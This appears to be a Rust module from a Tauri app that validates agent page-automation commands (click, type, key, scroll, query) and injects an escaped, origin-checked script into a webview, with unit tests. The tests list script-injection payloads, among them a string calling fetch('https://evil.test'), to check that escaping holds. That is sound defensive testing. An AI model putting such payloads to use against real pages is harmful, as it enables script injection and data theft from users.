use std::collections::HashMap;
use std::sync::Mutex;
use std::sync::mpsc::{SyncSender, sync_channel};
use std::time::{Duration, Instant};

use serde_json::{Map, Value, json};

use super::state::Area;
use crate::profile_host::ProfileHost;

pub const PAGE_TIMEOUT: Duration = Duration::from_secs(5);
pub const TEXT_MAX: usize = 10_000;
pub const SELECTOR_MAX: usize = 1_000;
pub const QUERY_MAX: u64 = 500;
pub const SCROLL_MAX: f64 = 1_000_000.0;
pub const REPLY_MAX: usize = 1024 * 1024;

const METHODS: [&str; 5] = [
    "page.scroll",
    "page.click",
    "page.type",
    "page.key",
    "page.query",
];

const NAMED_KEYS: [&str; 13] = [
    "Enter",
    "Escape",
    "Tab",
    "Backspace",
    "Delete",
    "ArrowUp",
    "ArrowDown",
    "ArrowLeft",
    "ArrowRight",
    "Home",
    "End",
    "PageUp",
    "PageDown",
];

const MODIFIERS: [&str; 4] = ["shift", "ctrl", "alt", "meta"];

const PAGE_CODES: [&str; 6] = [
    "not_found",
    "bad_target",
    "not_editable",
    "bad_params",
    "page_failed",
    "page_timeout",
];

const SCRIPT: &str = include_str!("input.js");

#[derive(Debug, Clone, PartialEq)]
pub struct PageError {
    pub code: &'static str,
    pub message: String,
    pub area: Option<Area>,
}

impl PageError {
    pub fn new(code: &'static str, message: impl Into<String>) -> Self {
        Self {
            code,
            message: message.into(),
            area: None,
        }
    }

    fn bad(message: impl Into<String>) -> Self {
        Self::new("bad_params", message)
    }

    pub fn to_json(&self) -> Value {
        json!({ "code": self.code, "message": self.message, "area": self.area.map(Area::name) })
    }
}

pub fn is_page_method(method: &str) -> bool {
    METHODS.contains(&method)
}

pub fn area_of(method: &str) -> Area {
    if method == "page.query" {
        Area::Shot
    } else {
        Area::Input
    }
}

fn finite(value: &Value, name: &str, limit: f64) -> Result<f64, PageError> {
    value
        .as_f64()
        .filter(|n| n.is_finite() && n.abs() <= limit)
        .ok_or_else(|| PageError::bad(format!("{name} must be a number within ±{limit}")))
}

fn target(value: &Value, required: bool) -> Result<Option<Value>, PageError> {
    let object = match value {
        Value::Null if !required => return Ok(None),
        Value::Object(object) => object,
        _ => {
            return Err(PageError::bad(
                "target must be { selector }, { text } or { x, y }",
            ));
        }
    };
    let kinds = ["selector", "text", "x"]
        .iter()
        .filter(|key| object.contains_key(**key))
        .count();
    if kinds != 1 {
        return Err(PageError::bad(
            "target takes exactly one of selector, text, or x and y",
        ));
    }
    if let Some(selector) = object.get("selector") {
        return match selector.as_str() {
            Some(text) if !text.trim().is_empty() && text.len() <= SELECTOR_MAX => {
                Ok(Some(json!({ "selector": text })))
            }
            _ => Err(PageError::bad(format!(
                "target.selector must be 1 to {SELECTOR_MAX} characters"
            ))),
        };
    }
    if let Some(text) = object.get("text") {
        return match text.as_str() {
            Some(text) if !text.trim().is_empty() && text.len() <= SELECTOR_MAX => {
                Ok(Some(json!({ "text": text })))
            }
            _ => Err(PageError::bad(format!(
                "target.text must be 1 to {SELECTOR_MAX} characters"
            ))),
        };
    }
    let x = finite(
        object.get("x").unwrap_or(&Value::Null),
        "target.x",
        SCROLL_MAX,
    )?;
    let y = finite(
        object.get("y").unwrap_or(&Value::Null),
        "target.y",
        SCROLL_MAX,
    )?;
    Ok(Some(json!({ "x": x, "y": y })))
}

fn axis_pair(value: &Value, name: &str, ends: bool) -> Result<Value, PageError> {
    let Value::Object(object) = value else {
        return Err(PageError::bad(format!("{name} must be {{ x?, y? }}")));
    };
    if object.keys().any(|key| key != "x" && key != "y") || object.is_empty() {
        return Err(PageError::bad(format!("{name} takes x and/or y")));
    }
    let mut out = Map::new();
    for (key, item) in object {
        let entry = match item.as_str() {
            Some("end") if ends => json!("end"),
            Some("start") if ends => json!(0),
            _ => json!(finite(item, &format!("{name}.{key}"), SCROLL_MAX)?),
        };
        out.insert(key.clone(), entry);
    }
    Ok(Value::Object(out))
}

fn key_name(value: &Value) -> Result<String, PageError> {
    let key = value.as_str().unwrap_or_default();
    let single = key.chars().count() == 1 && !key.chars().any(char::is_control);
    if NAMED_KEYS.contains(&key) || single {
        Ok(key.to_string())
    } else {
        Err(PageError::bad(format!(
            "key must be one character or one of {}",
            NAMED_KEYS.join(", ")
        )))
    }
}

fn modifiers(value: &Value) -> Result<Vec<String>, PageError> {
    match value {
        Value::Null => Ok(Vec::new()),
        Value::Array(items) => items
            .iter()
            .map(|item| match item.as_str() {
                Some(name) if MODIFIERS.contains(&name) => Ok(name.to_string()),
                _ => Err(PageError::bad(format!(
                    "modifiers take {}",
                    MODIFIERS.join(", ")
                ))),
            })
            .collect(),
        _ => Err(PageError::bad("modifiers must be a list")),
    }
}

pub fn checked(method: &str, params: &Value) -> Result<Value, PageError> {
    let params = match params {
        Value::Null => &Value::Object(Map::new()),
        Value::Object(_) => params,
        _ => return Err(PageError::bad("params must be an object")),
    };
    let mut out = Map::new();
    let insert_target = |out: &mut Map<String, Value>, required: bool| {
        target(&params["target"], required).map(|found| {
            if let Some(found) = found {
                out.insert("target".into(), found);
            }
        })
    };
    match method {
        "page.click" => insert_target(&mut out, true)?,
        "page.type" => {
            insert_target(&mut out, false)?;
            match params["text"].as_str() {
                Some(text) if !text.is_empty() && text.chars().count() <= TEXT_MAX => {
                    out.insert("text".into(), json!(text));
                }
                _ => {
                    return Err(PageError::bad(format!(
                        "text must be 1 to {TEXT_MAX} characters"
                    )));
                }
            }
            match &params["clear"] {
                Value::Null => {}
                Value::Bool(clear) => {
                    out.insert("clear".into(), json!(clear));
                }
                _ => return Err(PageError::bad("clear must be a boolean")),
            }
        }
        "page.key" => {
            insert_target(&mut out, false)?;
            out.insert("key".into(), json!(key_name(&params["key"])?));
            out.insert("modifiers".into(), json!(modifiers(&params["modifiers"])?));
        }
        "page.scroll" => {
            insert_target(&mut out, false)?;
            match (&params["by"], &params["to"]) {
                (Value::Null, Value::Null) | (Value::Object(_), Value::Object(_)) => {
                    return Err(PageError::bad("page.scroll takes by or to, not both"));
                }
                (by, Value::Null) => {
                    out.insert("by".into(), axis_pair(by, "by", false)?);
                }
                (Value::Null, to) => {
                    out.insert("to".into(), axis_pair(to, "to", true)?);
                }
                _ => return Err(PageError::bad("page.scroll takes by or to, not both")),
            }
        }
        "page.query" => {
            insert_target(&mut out, false)?;
            match &params["limit"] {
                Value::Null => {}
                limit => match limit.as_u64().filter(|n| (1..=QUERY_MAX).contains(n)) {
                    Some(n) => {
                        out.insert("limit".into(), json!(n));
                    }
                    None => {
                        return Err(PageError::bad(format!("limit must be 1 to {QUERY_MAX}")));
                    }
                },
            }
        }
        _ => return Err(PageError::bad(format!("unknown page method {method}"))),
    }
    Ok(Value::Object(out))
}

pub fn js_literal(value: &Value) -> String {
    serde_json::to_string(value)
        .unwrap_or_else(|_| "null".to_string())
        .replace('\u{2028}', "\\u2028")
        .replace('\u{2029}', "\\u2029")
        .replace('<', "\\u003c")
}

pub fn script(origin: &str, id: &str, method: &str, params: &Value, deadline_ms: u64) -> String {
    format!(
        "(() => {{\nif (location.origin !== {origin}) return;\nconst ID = {id};\nconst METHOD = {method};\nconst PARAMS = {params};\nconst DEADLINE = {deadline_ms};\n{SCRIPT}\n}})();",
        origin = js_literal(&json!(origin)),
        id = js_literal(&json!(id)),
        method = js_literal(&json!(method)),
        params = js_literal(params),
    )
}

#[derive(Default)]
pub struct PageReplies {
    waiting: Mutex<HashMap<String, SyncSender<Value>>>,
}

impl PageReplies {
    fn wait_for(&self, id: &str) -> std::sync::mpsc::Receiver<Value> {
        let (sender, receiver) = sync_channel(1);
        self.waiting
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .insert(id.to_string(), sender);
        receiver
    }

    fn forget(&self, id: &str) {
        self.waiting
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .remove(id);
    }

    pub fn deliver(&self, id: &str, reply: Value) -> bool {
        let sender = self
            .waiting
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .remove(id);
        sender.is_some_and(|sender| sender.try_send(reply).is_ok())
    }

    #[cfg(test)]
    fn pending(&self) -> usize {
        self.waiting
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .len()
    }
}

pub fn outcome(reply: Value) -> Result<Value, PageError> {
    if reply["ok"] == true {
        return Ok(reply.get("result").cloned().unwrap_or(Value::Null));
    }
    let code = reply["code"]
        .as_str()
        .and_then(|code| PAGE_CODES.iter().find(|known| **known == code).copied())
        .unwrap_or("page_failed");
    let message: String = reply["message"]
        .as_str()
        .unwrap_or("the page could not do this")
        .chars()
        .take(500)
        .collect();
    Err(PageError::new(code, message))
}

pub fn await_reply(
    replies: &PageReplies,
    id: &str,
    send: impl FnOnce() -> Result<(), String>,
    timeout: Duration,
) -> Result<Value, PageError> {
    let receiver = replies.wait_for(id);
    if let Err(error) = send() {
        replies.forget(id);
        return Err(PageError::new("page_failed", error));
    }
    let reply = receiver.recv_timeout(timeout);
    replies.forget(id);
    match reply {
        Ok(reply) => outcome(reply),
        Err(_) => Err(PageError::new(
            "page_timeout",
            format!(
                "the page did not answer within {} s; it may be loading or busy, and an action it had already started may still have happened, so check with page_query or a screenshot before trying again",
                timeout.as_secs()
            ),
        )),
    }
}

pub fn request(host: &ProfileHost, method: &str, params: &Value) -> Result<Value, PageError> {
    let params = checked(method, params)?;
    let area = area_of(method);
    super::agent_may_with_studio(host, area).map_err(|error| PageError {
        code: "not_allowed",
        message: error.message,
        area: Some(area),
    })?;
    let origin = crate::bridge::origin(host)
        .ok_or_else(|| PageError::new("page_failed", "this profile's page is not ready yet"))?;
    let replies = host
        .get::<PageReplies>()
        .ok_or_else(|| PageError::new("page_failed", "this profile's page is not ready yet"))?;
    let webview = host
        .main_webview()
        .ok_or_else(|| PageError::new("page_failed", "this profile has no DoU page"))?;
    let id = uuid::Uuid::new_v4().simple().to_string();
    let started = Instant::now();
    let deadline_ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|now| (now + PAGE_TIMEOUT).as_millis() as u64)
        .unwrap_or(0);
    host.log(&format!("page {method} {id} started"));
    let result = await_reply(
        &replies,
        &id,
        || {
            webview
                .eval(script(&origin, &id, method, &params, deadline_ms))
                .map_err(|e| e.to_string())
        },
        PAGE_TIMEOUT,
    );
    host.log(&format!(
        "page {method} {id} {} in {} ms",
        match &result {
            Ok(_) => "answered",
            Err(error) => error.code,
        },
        started.elapsed().as_millis()
    ));
    result
}

#[tauri::command]
pub fn page_reply(
    webview: tauri::Webview,
    host: crate::profile_host::Host,
    bridge: crate::profile_host::Scoped<crate::bridge::Bridge>,
    id: String,
    reply: Value,
) -> Result<(), String> {
    bridge.admit_web(&webview)?;
    if id.len() > 64 || reply.to_string().len() > REPLY_MAX {
        return Err("the reply is too large".to_string());
    }
    if let Some(replies) = host.get::<PageReplies>() {
        replies.deliver(&id, reply);
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const HOSTILE: [&str; 8] = [
        "\"]'); alert(1); //",
        "</script><script>alert(1)</script>",
        "`${alert(1)}`",
        "a\u{2028}b\u{2029}c",
        "\\\"; alert(1); \"",
        "\n})(); alert(1); (() => {\n",
        "\u{0}\u{1f}",
        "'; }); fetch('https://evil.test'); //",
    ];

    fn literal_round_trips(literal: &str, value: &Value) {
        assert!(!literal.contains('\n'), "{literal}");
        assert!(!literal.contains('\u{2028}') && !literal.contains('\u{2029}'));
        assert!(!literal.contains('<'), "{literal}");
        let back: Value = serde_json::from_str(literal).expect("a JSON literal");
        assert_eq!(&back, value);
    }

    #[test]
    fn hostile_selectors_and_text_stay_inside_their_string_literals() {
        for hostile in HOSTILE {
            for params in [
                json!({ "target": { "selector": hostile } }),
                json!({ "target": { "text": hostile }, "text": hostile }),
            ] {
                let literal = js_literal(&params);
                literal_round_trips(&literal, &params);
                let built = script("https://dou-dev.chatic.io", "abc", "page.type", &params, 42);
                let prefix = format!(
                    "(() => {{\nif (location.origin !== \"https://dou-dev.chatic.io\") return;\nconst ID = \"abc\";\nconst METHOD = \"page.type\";\nconst PARAMS = {literal};\nconst DEADLINE = 42;\n"
                );
                assert!(built.starts_with(&prefix), "{hostile}");
                assert!(built.ends_with(&format!("{SCRIPT}\n}})();")));
                assert_eq!(built.len(), prefix.len() + SCRIPT.len() + "\n})();".len());
            }
        }
    }

    #[test]
    fn a_hostile_origin_or_id_is_quoted_too() {
        let built = script(
            "https://a\"; alert(1); \"",
            "x\"; alert(2); \"",
            "page.key",
            &json!({}),
            1,
        );
        assert!(built.contains("location.origin !== \"https://a\\\"; alert(1); \\\"\""));
        assert!(built.contains("const ID = \"x\\\"; alert(2); \\\"\";"));
    }

    #[test]
    fn the_script_answers_through_page_reply_and_checks_the_origin_first() {
        let built = script("https://dou.chatic.io", "id", "page.query", &json!({}), 7);
        assert!(built.contains("\nconst DEADLINE = 7;\n"));
        assert!(SCRIPT.contains("if (Date.now() > DEADLINE)"));
        assert!(
            built.starts_with(
                "(() => {\nif (location.origin !== \"https://dou.chatic.io\") return;"
            )
        );
        assert!(SCRIPT.contains("invoke('page_reply', { id: ID, reply })"));
        assert!(!SCRIPT.contains("eval("));
        assert!(!SCRIPT.contains("new Function"));
        assert!(!SCRIPT.contains("innerHTML"));
    }

    #[test]
    fn targets_take_exactly_one_kind() {
        let ok = |params: Value| checked("page.click", &params).expect("ok")["target"].clone();
        assert_eq!(
            ok(json!({ "target": { "selector": "#send" } })),
            json!({ "selector": "#send" })
        );
        assert_eq!(
            ok(json!({ "target": { "text": "Send" } })),
            json!({ "text": "Send" })
        );
        assert_eq!(
            ok(json!({ "target": { "x": 10, "y": 20.5 } })),
            json!({ "x": 10.0, "y": 20.5 })
        );
        for bad in [
            json!({}),
            json!({ "target": "#send" }),
            json!({ "target": {} }),
            json!({ "target": { "selector": "a", "text": "b" } }),
            json!({ "target": { "selector": "" } }),
            json!({ "target": { "selector": "a".repeat(SELECTOR_MAX + 1) } }),
            json!({ "target": { "x": 1 } }),
            json!({ "target": { "x": "1", "y": 2 } }),
            json!({ "target": { "x": f64::MAX, "y": 2 } }),
        ] {
            assert_eq!(
                checked("page.click", &bad).expect_err("bad").code,
                "bad_params",
                "{bad}"
            );
        }
    }

    #[test]
    fn type_key_scroll_and_query_check_their_values() {
        let typed = checked(
            "page.type",
            &json!({ "text": "hi", "clear": true, "extra": 1 }),
        )
        .expect("type");
        assert_eq!(typed, json!({ "text": "hi", "clear": true }));
        for bad in [
            json!({}),
            json!({ "text": "" }),
            json!({ "text": 3 }),
            json!({ "text": "x".repeat(TEXT_MAX + 1) }),
            json!({ "text": "a", "clear": "yes" }),
        ] {
            assert!(checked("page.type", &bad).is_err(), "{bad}");
        }
        assert_eq!(
            checked("page.key", &json!({ "key": "Enter" })).expect("key"),
            json!({ "key": "Enter", "modifiers": [] })
        );
        assert_eq!(
            checked("page.key", &json!({ "key": "a", "modifiers": ["meta"] })).expect("key")["modifiers"],
            json!(["meta"])
        );
        for bad in [
            json!({}),
            json!({ "key": "Enterr" }),
            json!({ "key": "ab" }),
            json!({ "key": "\n" }),
            json!({ "key": "a", "modifiers": ["hyper"] }),
            json!({ "key": "a", "modifiers": "meta" }),
        ] {
            assert!(checked("page.key", &bad).is_err(), "{bad}");
        }
        assert_eq!(
            checked("page.scroll", &json!({ "by": { "y": 400 } })).expect("by"),
            json!({ "by": { "y": 400.0 } })
        );
        assert_eq!(
            checked(
                "page.scroll",
                &json!({ "to": { "y": "end", "x": "start" } })
            )
            .expect("to"),
            json!({ "to": { "y": "end", "x": 0 } })
        );
        for bad in [
            json!({}),
            json!({ "by": { "y": 1 }, "to": { "y": 1 } }),
            json!({ "by": {} }),
            json!({ "by": { "z": 1 } }),
            json!({ "by": { "y": "end" } }),
            json!({ "to": 4 }),
        ] {
            assert!(checked("page.scroll", &bad).is_err(), "{bad}");
        }
        assert_eq!(
            checked("page.query", &Value::Null).expect("query"),
            json!({})
        );
        assert!(checked("page.query", &json!({ "limit": 0 })).is_err());
        assert!(checked("page.query", &json!({ "limit": QUERY_MAX + 1 })).is_err());
        assert!(checked("page.nope", &json!({})).is_err());
        assert!(checked("page.query", &json!([1])).is_err());
    }

    #[test]
    fn input_methods_need_the_input_area_and_query_needs_shot() {
        for method in ["page.scroll", "page.click", "page.type", "page.key"] {
            assert_eq!(area_of(method), Area::Input);
            assert!(is_page_method(method));
        }
        assert_eq!(area_of("page.query"), Area::Shot);
        assert!(!is_page_method("page.eval"));
    }

    #[test]
    fn replies_pair_by_id_and_time_out_alone() {
        let replies = std::sync::Arc::new(PageReplies::default());
        let other = std::sync::Arc::clone(&replies);
        let answered = await_reply(
            &replies,
            "one",
            move || {
                assert!(!other.deliver("two", json!({ "ok": true, "result": 2 })));
                assert!(other.deliver("one", json!({ "ok": true, "result": 1 })));
                Ok(())
            },
            Duration::from_secs(1),
        );
        assert_eq!(answered, Ok(json!(1)));
        let silent = await_reply(&replies, "three", || Ok(()), Duration::from_millis(20));
        assert_eq!(silent.expect_err("timeout").code, "page_timeout");
        assert_eq!(replies.pending(), 0);
        assert!(!replies.deliver("three", json!({ "ok": true })));
        let failed = await_reply(
            &replies,
            "four",
            || Err("gone".into()),
            Duration::from_secs(1),
        );
        assert_eq!(failed.expect_err("failed").code, "page_failed");
        assert_eq!(replies.pending(), 0);
    }

    #[test]
    fn concurrent_requests_each_get_their_own_answer() {
        let replies = std::sync::Arc::new(PageReplies::default());
        let workers: Vec<_> = (0..8)
            .map(|n| {
                let replies = std::sync::Arc::clone(&replies);
                std::thread::spawn(move || {
                    let id = format!("req-{n}");
                    let deliverer = std::sync::Arc::clone(&replies);
                    let reply_id = id.clone();
                    await_reply(
                        &replies,
                        &id,
                        move || {
                            std::thread::spawn(move || {
                                std::thread::sleep(Duration::from_millis(10 * (8 - n)));
                                deliverer.deliver(&reply_id, json!({ "ok": true, "result": n }));
                            });
                            Ok(())
                        },
                        Duration::from_secs(2),
                    )
                })
            })
            .collect();
        for (n, worker) in workers.into_iter().enumerate() {
            assert_eq!(worker.join().expect("join"), Ok(json!(n as u64)));
        }
    }

    #[test]
    fn a_page_failure_keeps_only_known_codes_and_a_short_message() {
        let known = outcome(json!({ "ok": false, "code": "not_found", "message": "no Send" }));
        assert_eq!(known, Err(PageError::new("not_found", "no Send")));
        let unknown =
            outcome(json!({ "ok": false, "code": "not_allowed", "message": "x".repeat(900) }))
                .expect_err("err");
        assert_eq!(unknown.code, "page_failed");
        assert_eq!(unknown.message.len(), 500);
        assert_eq!(outcome(json!({ "ok": true })), Ok(Value::Null));
    }
}
